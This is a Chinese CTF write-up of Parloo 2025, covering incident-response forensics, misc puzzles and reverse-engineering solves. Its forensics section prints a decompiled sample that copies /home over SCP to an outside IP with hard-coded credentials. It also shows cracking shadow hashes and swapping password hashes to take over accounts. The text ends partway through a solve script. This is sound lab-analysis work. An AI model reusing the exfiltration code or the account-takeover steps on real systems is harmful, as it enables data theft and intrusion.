---
title: Parloo杯 2025
author: seandictionary
blog_name: SeanBlog
blog_url: https://seandictionary.top/
source_url: https://seandictionary.top/articles/parloo-bei-2025
published_at: '2025-05-22'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- Crypto
- Misc
- Parloo
- Reverse
- Web
- WriteUp
- 应急响应
summary: 队伍名：m43Tc2x 单位：南京邮电大学 RK.10 RP.5420 应急响应 1 1 | Soap 访问webserver的/var/log//nginx/error.log.1 ! /uploads/article imports/parloo
  bei 2025/1788675587100 d2f85096 8b
license: 版权归原作者所有
content_hash: sha256:0324d3655b80f8e03a85b3723b92e85156c80f171487d7c2215e12ea628ca27f
---

> **原文标题**：Parloo杯 2025
> **作者 / 博客**：seandictionary（[SeanBlog](https://seandictionary.top/)）
> **原文链接**：<https://seandictionary.top/articles/parloo-bei-2025>
> **发布日期**：2025-05-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

队伍名：m43Tc2x

单位：南京邮电大学

RK.10

RP.5420

## 应急响应

### 1-1 | Soap

访问webserver的/var/log//nginx/error.log.1

![](./images/01.webp)

### 1-2 | Pure

```bash
sudo -i
docker ps -a
docker exec -it ec87eb8a81c7 /bin/sh
ls
cat clean.sh
```

![](./images/02.webp)

palu{192.168.31.11}

### 1-4 | Soap

打开win10的zjl账号，猜一下密码是zjl

然后乱点到task找到flag

![](./images/03.webp)

palu{pc3_zgsfqwerlkssaw}

### 1-5 | Soap

命令 Get-ChildItem -Path C:\ -Recurse -Force | Select-String -Pattern “palu{” -CaseSensitive > C:\SearchResult_Flag_ps.txt全局扫flag

![](./images/04.webp)

palu{nizhidaowoyouduoainima}

### 1-7 | Soap

win10的admin账户密码为zjl@123，进去后在回收站里面的简历.exe就是钓鱼文件，转成md5

![](./images/05.webp)

### 1-8 | Pure

同样那个界面访问uploads然后ls再查看shell.php

![](./images/06.webp)

palu{hack}

### 1-10 | Pure

![](./images/07.webp)

查看日志发现尝试用a.php攻击，那么就找到a.php发现webshell密码

palu{00232}

### 2-1 | Sean

堡垒机里点击即送

![](./images/08.webp)

### 2-2 | Sean

进WAF页面发现有很多拦截数据，同时不支持导出，那就只能从后台找了，先扫一遍有哪些docker容器

![](./images/09.webp)

safeline-pg就是数据库容器，然后查看该容器的环境变量来获得用户名密码

![](./images/10.webp)

然后登陆进该数据库，查看所有表命中出包含palu{的字段

![](./images/11.webp)

### 2-3 | Sean

进入1Panel面板发现没有数据库，选择从服务器端同步，就能发现有一张flag的表，于是选择备份，并下载到本地，打开，得到flag

![](./images/12.webp)

![](./images/13.png)

### 2-4 | Sean

要拿攻击者IP肯定看防火墙，然后直接看日志，把可能的IP都试了一下

![](./images/14.webp)

palu{192.168.20.107}

### 2-6 | Sean

Docker先进nginx的容器，然后查看日志

![](./images/15.webp)

![](./images/16.webp)

palu{key.txt}

### 2-7 | Sean

要找一些明显不会在电脑中存在的信息，那么肯定从上面泄露的文件中找。查找key.txt位置

![](./images/17.png)

![](./images/18.webp)

palu{[parloo@parloo.com](mailto:parloo@parloo.com)}

### 2-8 | Sean

![](./images/19.webp)

palu{192.168.20.108}

### 2-9 | Sean

sshserver的账户密码

同样的查看/etc/passwd和/etc/shadow

![](./images/20.webp)

yyyj9TbLw/vAsrL.71gbi6NQPhI/bLw/vAsrL.71gbi6NQPhI/bLw/vAsrL.71gbi6NQPhI/lpN9vHI0MYs/YL19ERrpaRpdrC37f5ya520xeG9BGiC

然后用John爆破一下，靠，rockyou字典爆了一两个小时都没出，只能换方法，从弱密码上考虑，于是用parloo，2025，palu等等字段排列组合，自己生成了一个字典（这里规则要加上$，以及年份要加上2025）

![](./images/21.webp)

然后用John爆破，最终确定密码是parloo

![](./images/22.webp)

palu{parloo/parloo}

### 2-10 | Sean

![](./images/23.png)

palu{hi_2025_parloo_is_hack}

### 2-12 | Sean

2-32中讲到的那个aa木马文件，扔云沙箱里直接看到连接地址

![](./images/24.webp)

palu{47.101.213.153}

### 2-15 | Sean

![](./images/25.webp)

### 2-18 | Sean

![](./images/26.webp)

显然是hack用户名，palu{d78b6f30225cdc811adfe8d4e7c9fd34}

### 2-19 | Sean

![](./images/27.webp)

### 2-24 | Sean

Parloo03的电脑上，在菜单栏的启动项里找到了恶意维权软件

![](./images/28.webp)

palu{svhost}

### 2-25 | Sean

乱逛文件夹的时候找到这个，一眼发现是用pyinstaller打包的，显然不对

![](./images/29.webp)

所以导出，逆向pyinstaller，大致反编译得到这样的代码

```bash
#!/usr/bin/env python
# visit https://tool.lu/pyc/ for more information
# Version: Python 3.8

import os
import paramiko
from scp import SCPClient
from pathlib import Path

def create_ssh_client(server, port, username, password, key_path = (None, None)):
    '''
    创建SSH客户端连接
    '''
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
# WARNING: Decompyle incomplete

def transfer_directory(scp, local_path, remote_path):
    '''
    递归传输目录
    '''
    for item in os.listdir(local_path):
        local_item = os.path.join(local_path, item)
        if os.path.islink(local_item):
            print(f'''跳过符号链接: {local_item}''')
            continue
        remote_item = os.path.join(remote_path, item)
        if os.path.isdir(local_item):

            try:
                scp.mkdir(remote_item)
            finally:
                pass
            transfer_directory(scp, local_item, remote_item)
            continue
            print(f'''传输文件中: {local_item}''')
            scp.put(local_item, remote_item)
            continue
            return None

def main():
    ssh_config = {
        'server': '88.173.90.103',
        'port': 22,
        'username': 'ubuntu',
        'password': 'OOWPWPWADADA' }
    local_home = '/home'
    remote_base = '/home/ubuntu/backup_home'
# WARNING: Decompyle incomplete

if __name__ == '__main__':
    main()
```

palu{88.173.90.103}

### 2-26 | Sean

查看/var/log/parloo/command.log

![](./images/30.webp)

palu{np85qqde.requestrepo.com}

### 2-27 | Sean

WAF面板查看所有利用反击序列化漏洞的攻击，尝试三个端口

![](./images/31.webp)

palu{9999}

### 2-30 | Sean

cat /etc/passwd 查看用户

cat /etc/shadow 查看密码hash

![](./images/32.webp)

John爆破hash得到123456

palu{parloohack/123456}

### 2-32 | Sean

找到这么一个aa文件，下载本地后被火绒识别为木马查杀，于是计算其文件的md5

![](./images/33.webp)

palu{4123940b3911556d4bf79196cc008bf4}

### 2-33 | Sean

![](./images/34.webp)

palu{X5E1yklz1oAdyHBZ}

### 2-34 | Sean

考虑到很多题目都是连续的，猛然发现上一题的用户名像是无意义数字，感觉有点像QQ号，于是去翻找到这个QQ号的空间，得到github ID：ParlooSEc

### 2-35 | Sean

于是，这个直接秒了<https://github.com/ParlooSEc/fffflllgggg>

palu{s5o3WkX33hptyJjk}

### 2-36 | Sean

![](./images/35.webp)

palu{99}

### 2-37 | Sean

取证大师先把SYSTEM和SAM文件分离出来

![](./images/36.webp)

然后使用SAMInside提取NTLM哈希值，自动爆破

![](./images/37.webp)

palu{123456}

### 2-38 | Sean

从1Panel页面备份并下载gitea数据库

![](./images/38.webp)

Ctrl+F查找palu得到flag

![](./images/39.webp)

palu{crP1ZIVfqrkfdhGy}

### 2-39 | Sean

先新建一个账号，然后在数据库中把新账号的密码和两个盐值替换到hack和admin账号下面，重新上传SQL，就能用新账号密码登陆hack和admin账号。然后重启docker服务

![](./images/40.webp)

palu{FO65SruuTukdpBS5}

### 2-40 | Sean

按常规，先看各个用户的默认路径下有没有奇怪的东西，ubuntu用户下没有，然后sudo su root在root用户下找到奇怪文件.a，取证大师提取出来后扔沙箱

![](./images/41.webp)

palu{ba7c9fc1ff58b48d0df5c88d2fcc5cd1}

### 2-41 | Sean

IDA打开，直接函数名就写明白了实现功能

![](./images/42.webp)

palu{simulate_network_communication}

### 2-43 | Sean

上图，直接从函数名得到

palu{simulate_privilege_escalation}

### 2-44 | Sean

palu02的聊天界面能找到

![](./images/43.webp)

显然使用者就是被钓鱼的用户，用户名Parloo-子怡

palu{Parloo-子怡}

### 2-45 | Sean

还是上图，显示了文件路径

palu{C:\Users\Public\Nwt\cache\recv\Parloo-沉沉}

### 2-46 | Sean

提取回执.exe，直接扔沙箱

![](./images/44.webp)

palu{47.101.213.153}

### 2-47 | Sean

![](./images/45.webp)

palu{admin/admin@qwer}

## Misc

### 签到 | Soap

关注三个微信公众号拿三段flag

### 时间循环的信使 | Sean

题目描述说的很明白，按时间排序，然后和flag头的十六进制70 61 6c 75 7b对比了一下发现就是按顺序排列的

```python
from Crypto.Util.number import *

lis = []
with open(r"C:\Users\SeanL\Downloads\timeloop.log", "r") as f:
    while True:
        if not (tmp := f.readline()):
            break
        tmp = tmp.strip().split("|")
        lis += [(int(tmp[0]), tmp[1])]

lis.sort(key=lambda x: x[0])

ans = ""
for i in lis:
    if len(set(i[1])) == 1:
        ans += i[1][0]
print(long_to_bytes(int(ans, 16)))

# palu{Time_1s_cycl1c@l_0x}
```

### 时间折叠（TimeFold Paradox） | Sean

试了一下感觉像是异或了一个数，发现确实如此，key是142

```python
with open(r"C:\Users\SeanL\Downloads\timefold.log", "r") as f:
    lines = [line.strip().split(" ") for line in f if line.strip()]

ans = ""
for i in lines[1:-1]:
    ans += chr(int(i[-2][-2:],16)^142)
print(ans)

# palu{This_is_A_Sample_Flag_Change_Me!!}
```

### 时空交织的密语 | Sean

一样，观察一下16进制就发现每4个字节的最后一位十六进制组合在一起就能拼成flag头，70 61 6c 75 7b

```python
from Crypto.Util.number import *

tmp = open(r"C:\Users\SeanL\Downloads\timestream.bin", "rb").read()

ans = ""
for i in range(7,len(tmp)-1,4):
    ans += hex(tmp[i]%0x10)[2:]

print(long_to_bytes(int(ans,16)))
```

palu{Time_1s_B1nary_Whisper}

### TopSecret | Sean

整体翻了一下发现在37页有文字重叠，用ps打开把盖在上面的文字挪开

![](./images/46.webp)

palu{You_re_a_real_50w}

### screenshot | Sean

ps大法，直接曝光到有细微区别，然后颜色曲线直接拉满

![](./images/47.webp)

### 几何闪烁的秘密 | Sean

先把每一帧出现的字母按顺序提取出来，发现如果按竖着看，就和TopSecret里的Base64一样开头了

```
cYbb
GX2W
FNZV
s0f0
XX2n
tJVl
tfvg
cYbb
FNZV
s0f0
dZZc
XX2n
tfv9
cYbb
GX2W
FNZV
dZZc
XX2n
tJVl
tfvg
```

![](./images/48.png)

显然中间有几个是扰乱项，所以要剔除，也就是最终只取头尾各四个得到

```
cYbb
GX2W
FNZV
s0f0
dZZc
XX2n
tJVl
tfvg
```

然后Base64得到palu{master_of_geometry}

### 量子迷宫 | Sean

附件名字提醒了是b85，直接将全文放在cyberchef里面，然后得到一串描述量子状态的文字

然后将每个量子之后的01拼在一起，就是flag

```python
from Crypto.Util.number import *

s = """
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Y Gate PHOTON: 2492°
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → X Gate PHOTON: 9059°
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → Y Gate PHOTON: 3236°
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → Y Gate PHOTON: 0343°
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate PHOTON: 4924°
QUBIT|1⟩ → Z Gate PHOTON: 9845°
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate PHOTON: 8636°
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → Z Gate PHOTON: 3338°
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Y Gate PHOTON: 9330°
QUBIT|1⟩ → X Gate PHOTON: 6444°
QUBIT|1⟩ → Z Gate PHOTON: 7332°
QUBIT|1⟩ → Z Gate PHOTON: 2802°
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Y Gate PHOTON: 7495°
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → Z Gate PHOTON: 2260°
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Y Gate PHOTON: 3385°
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → Y Gate
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → X Gate PHOTON: 6747°
QUBIT|0⟩ → Z Gate PHOTON: 7225°
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → X Gate PHOTON: 1308°
QUBIT|1⟩ → Y Gate PHOTON: 3430°
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → Z Gate PHOTON: 9519°
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → X Gate PHOTON: 0681°
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → Z Gate PHOTON: 5267°
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → X Gate PHOTON: 0578°
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate PHOTON: 4193°
QUBIT|1⟩ → Y Gate PHOTON: 7897°
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → Z Gate PHOTON: 3655°
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Y Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → X Gate PHOTON: 7451°
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Y Gate PHOTON: 3026°
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate PHOTON: 0545°
QUBIT|1⟩ → Z Gate PHOTON: 3109°
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Y Gate PHOTON: 5961°
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → Y Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Y Gate PHOTON: 3891°
QUBIT|0⟩ → Z Gate PHOTON: 3526°
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Z Gate PHOTON: 0700°
QUBIT|0⟩ → Y Gate PHOTON: 2206°
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Y Gate PHOTON: 5413°
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → X Gate PHOTON: 5012°
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → X Gate PHOTON: 4919°
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → X Gate PHOTON: 7619°
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Y Gate PHOTON: 4026°
QUBIT|1⟩ → Y Gate PHOTON: 1952°
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → X Gate PHOTON: 7901°
QUBIT|1⟩ → Y Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate PHOTON: 3892°
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → Z Gate PHOTON: 4439°
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Z Gate PHOTON: 3298°
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → X Gate PHOTON: 9048°
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate PHOTON: 0633°
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → X Gate PHOTON: 8723°
QUBIT|0⟩ → X Gate PHOTON: 4862°
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate PHOTON: 3813°
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Y Gate PHOTON: 9300°
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → Z Gate PHOTON: 0159°
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → X Gate PHOTON: 9077°
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → X Gate PHOTON: 0583°
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → Y Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → X Gate PHOTON: 9046°
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → Y Gate PHOTON: 0098°
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → X Gate PHOTON: 2017°
QUBIT|1⟩ → Y Gate PHOTON: 0108°
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → X Gate PHOTON: 7067°
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Y Gate
QUBIT|1⟩ → Y Gate PHOTON: 6973°
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → Z Gate PHOTON: 1550°
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → Y Gate PHOTON: 4732°
QUBIT|0⟩ → Z Gate PHOTON: 6940°
QUBIT|1⟩ → X Gate PHOTON: 1123°
QUBIT|1⟩ → Z Gate PHOTON: 0032°
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → X Gate PHOTON: 6720°
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate PHOTON: 0875°
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → X Gate PHOTON: 8508°
QUBIT|1⟩ → Y Gate
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → X Gate PHOTON: 9894°
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → X Gate PHOTON: 7651°
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → Z Gate PHOTON: 7204°
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → X Gate
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → X Gate PHOTON: 2550°
QUBIT|1⟩ → X Gate PHOTON: 6890°
QUBIT|1⟩ → Y Gate PHOTON: 8092°
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → X Gate PHOTON: 0575°
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate PHOTON: 9590°
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Z Gate PHOTON: 6469°
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → Y Gate
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → Y Gate PHOTON: 7200°
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate PHOTON: 4411°
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Z Gate
QUBIT|0⟩ → Z Gate PHOTON: 8476°
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Y Gate PHOTON: 3776°
QUBIT|1⟩ → X Gate PHOTON: 8227°
QUBIT|1⟩ → X Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Y Gate PHOTON: 8469°
QUBIT|1⟩ → Y Gate PHOTON: 6517°
QUBIT|1⟩ → Y Gate
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate PHOTON: 3588°
QUBIT|1⟩ → Z Gate PHOTON: 8744°
QUBIT|0⟩ → Y Gate PHOTON: 8223°
QUBIT|1⟩ → Y Gate PHOTON: 2057°
QUBIT|0⟩ → Y Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Z Gate PHOTON: 9726°
QUBIT|0⟩ → Z Gate PHOTON: 7367°
QUBIT|1⟩ → Z Gate PHOTON: 5832°
QUBIT|1⟩ → X Gate PHOTON: 3121°
QUBIT|0⟩ → X Gate
QUBIT|1⟩ → Y Gate PHOTON: 0258°
QUBIT|0⟩ → Z Gate
QUBIT|0⟩ → X Gate
QUBIT|0⟩ → Z Gate
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → Y Gate
QUBIT|1⟩ → Z Gate
QUBIT|1⟩ → Y Gate
QUBIT|1⟩ → Y Gate PHOTON: 7832°
QUBIT|0⟩ → Y Gate
QUBIT|1⟩ → Y Gate PHOTON: 0422°
"""

s = s.split('\n')[1:-1]
res = ""
for i in s:
    res += i[6]
print(long_to_bytes(int(res, 2)))

# palu{aea437c12b149750383fe56727ec5344}
```

## Reverse

### encrypted | Soap

简单异或，用前缀palu{猜一下异或数字

```python
a='qcoq~Vh{e~bccocH^@Lgt{gt|g'
for i in range(len(a)):
    print(chr(ord(a[i])^(i+1)),end='')
# palu{PosltionalXOR_sample}
```

### CatchPalu | Soap

![](./images/49.png)

这一段hook了messageboxa的函数地址，在这段代码之后调用的messageboxa都会变成sub_401360

动态调试看看

这里flag输入要输入附件里面的假flag，也就是palu{P1au_D0nt_Bel1eve}，才能进入下面的messageboxa逻辑

进去就可以发现真正的比对函数，这里给硬编码的v8加密，似乎是魔改rc4，但不需要编写代码，直接进函数sub_CE1270，等函数走完看v8内存就行

![](./images/50.webp)

![](./images/51.webp)

ps：这里我做题的时候密钥被改变了，我当时手动修改回了forpalu，但这里复现写wp的时候密钥却是正确的，不知道什么情况…

### Asymmetric | Soap

又是一个go，长得很丑得耐心点看

![](./images/52.webp)

动态调试慢慢分析，可以发现其实是一个rsa，数据都给了，但是要因式分解，随便找个网站分一下

![](./images/53.webp)

```python
from Crypto.Util.number import inverse
N_str = "100000000000000106100000000000003093"
e = 65537
C_str = "94846032130173601911230363560972235"

N = int(N_str)
C = int(C_str)
p1 = 3
p2 = 47
p3 = 2287
p4 = 3101092514893
p5 = 100000000000000003
phi_N = (p1 - 1) * (p2 - 1) * (p3 - 1) * (p4 - 1) * (p5 - 1)
d = inverse(e, phi_N)

M = pow(C, d, N)
M_str = str(M)

print("计算出的输入字符串是:", M_str)
# 2279348573780051194351488552157565
a=2279348573780051194351488552157565
print(a.to_bytes(16,'big'))
# palu{3a5Y_R$A}
```

### PaluArray | Soap

简单的crackme，只不过函数长得很恶心

先根据字符串定位到主函数逻辑

![](./images/54.webp)

其实就是要让v13=1145141919810

至于v13的生成逻辑，要看sub_7FF6987E1994

![](./images/55.webp)

简单来说，就是根据传入的v4，在off_7FF6987E9B48里找索引值

动态调试可以发现，v4其实就是我们输入的字符串，那么先解出来我们输入的字符串是什么

```python
a=[0x50,0x61,0x6C,0x75,0x5F,0x39,0x39,0x36,0x21,0x3F]
b='1145141919810'
for i in b:
    print(chr(a[int(i,10)]),end='')
# aa_9a_a?a?!aP
```

把这个输入就得到flag了

![](./images/56.png)

### PaluFlat | Soap

.com文件，用7zip解压，解压得到一个1g的文件，有点吓人。。。

不过主要逻辑不难

![](./images/57.webp)

我们的输入经过函数401550加密，再与硬编码的密文比对即可

sub_401550被控制流平坦化混淆，有些难看

但我把这个函数丢给ai它直接就分析出来了…运气还行

![](./images/58.png)

```python
enc=[0x54,0x84,0x54,0x44,0xA4,0xB2,0x84,0x54,0x62,0x32,0x8F,0x54,0x62,0xB2,0x54,0x3,0x14,0x80,0x43]
def decrypt(ciphertext):
    key1 = "palu"
    key2 = "flat"
    plaintext = []
    for i, c in enumerate(ciphertext):
        # 选择密钥
        key = key1 if i % 2 == 0 else key2
        k = key[i % len(key)]
        # 解密步骤
        v11 = ~c & 0xFF          # 取反（注意处理符号）
        v11 = (v11 + 85) & 0xFF  # 加 85
        v11 = ((v11 << 4) | (v11 >> 4)) & 0xFF  # 交换高低四位
        plaintext.append(chr(v11 ^ ord(k)))      # 异或密钥
    return ''.join(plaintext)

print(decrypt(enc))

# palu{Fat_N0t_Flat!}
```

### palugogogo | Soap

简单的go逆向，我用的ida9版本可以直接显示函数符号，不知道低版本的怎么样，go逆向就是函数长得太丑了很难看，但动态调试分析并不难

这里一开始有个反调试，hook掉返回值过掉就行

![](./images/59.png)

具体比对逻辑在下面

![](./images/60.webp)

输入的flag经过encrypt这个函数加密，再与硬编码的密文比对，其中value与我们输入的无关，它是程序内部自生成的密钥，直接动调拿就可以

![](./images/61.png)

至于这个加密也是耐心动调分析就能出，一开始我测试了一下，发现是逐字节加密，加密逻辑如下

```python
a='palu{asdasdsajkhfjasf}'
value=0x4f
for i in range(len(a)):
    print(hex(ord(a[i])+value+(i%5)),end=',')
```

照着解密就可以

```python
enc=[0xbf,0xb1,0xbd,0xc7,0xce,0x96,0x80,0x98,0x82,0x9a,0x7f,0xaf,0xc1,0xb3,0xbf,0xc4,0xcd]
value=0x4f
for i in range(len(enc)):
    print(chr(enc[i]-value-(i%5)),end='')
# palu{G0G0G0_palu}
```

### ParlooChecker | Soap

个人感觉最难的一道题，太考验耐心了

apk逆向，但jadx看不出东西，转到jeb

![](./images/62.png)

主要加密比对逻辑被藏在本地c++库parloo里面，解压apk看一下so文件，so文件的导出表只有一个函数，就是oncreat3

![](./images/63.webp)

函数没任何符号，动调so文件又有些麻烦，只能一个个看了，前面的没什么用，直接看else部分

sub_29390、sub_291D0两个函数进行初始化，这部分使用rc4创建了后面加密要用的密钥，后面有很多函数都不用过多分析，大多起到混淆、分配内存或是格式化字符串作用

sub_28D30里面藏了一个xtea

![](./images/64.png)

大致逻辑如上，主要调用rc4生成密钥之类的，再调用tea加密原文，大多数函数都没有任何作用

ps：如果不用AI我可能要花更多时间。。。

```python
import struct
import sys

a=[0x99,0xDD,0x56,0xFF,0x6D,0xD9,0x55,0x54,0x42,0x4D,0x79,0x1A,0x34,0xB7,0x81,0x2F]
UNK_10170 = b''
for i in a:
    UNK_10170+=i.to_bytes(1)
b=[0x87,0xC1,0x56,0xC0,0x4C,0xF4,0x63,0x4F]
UNK_10180 = b''
for i in b:
    UNK_10180+=i.to_bytes(1)
enc=[0xA9,0xB,0x5C,0x1C,0xA3,0x41,0x88,0xCA,0x66,0xD9,0x77,0x1D,0x78,0x3,0x8E,0x7A,0xBA,0x7B,0xD4,0x90,0xCD,0x50,0x7,0x83,0x41,0x4A,0x82,0x9C,0x79,0x1D,0xCC,0x6F,0x9D,0x2F,0x39,0x2D,0xA2,0xDA,0x83,0x1B]
TARGET_CIPHERTEXT = b''
for i in enc:
    TARGET_CIPHERTEXT+=i.to_bytes(1)
def rc4_ksa(key):
    """RC4 Key-Scheduling Algorithm (based on sub_2C740)"""S = list(range(256))
    j = 0
    key_bytes = key
    key_len = len(key_bytes)

    for i in range(256):
        j = (j + S[i] + key_bytes[i % key_len]) % 256
        S[i], S[j] = S[j], S[i]
    return S

def rc4_prga_sub_293E0(initial_S, input_data):
    """RC4 Pseudo-Random Generation Algorithm (based on sub_293E0 loop)"""S = list(initial_S)
    output_data = bytearray(len(input_data))

    v8 = 0
    v7 = 0

    for k in range(len(input_data)):
        v8 = (v8 + 1) % 256
        v7 = (v7 + S[v8]) % 256
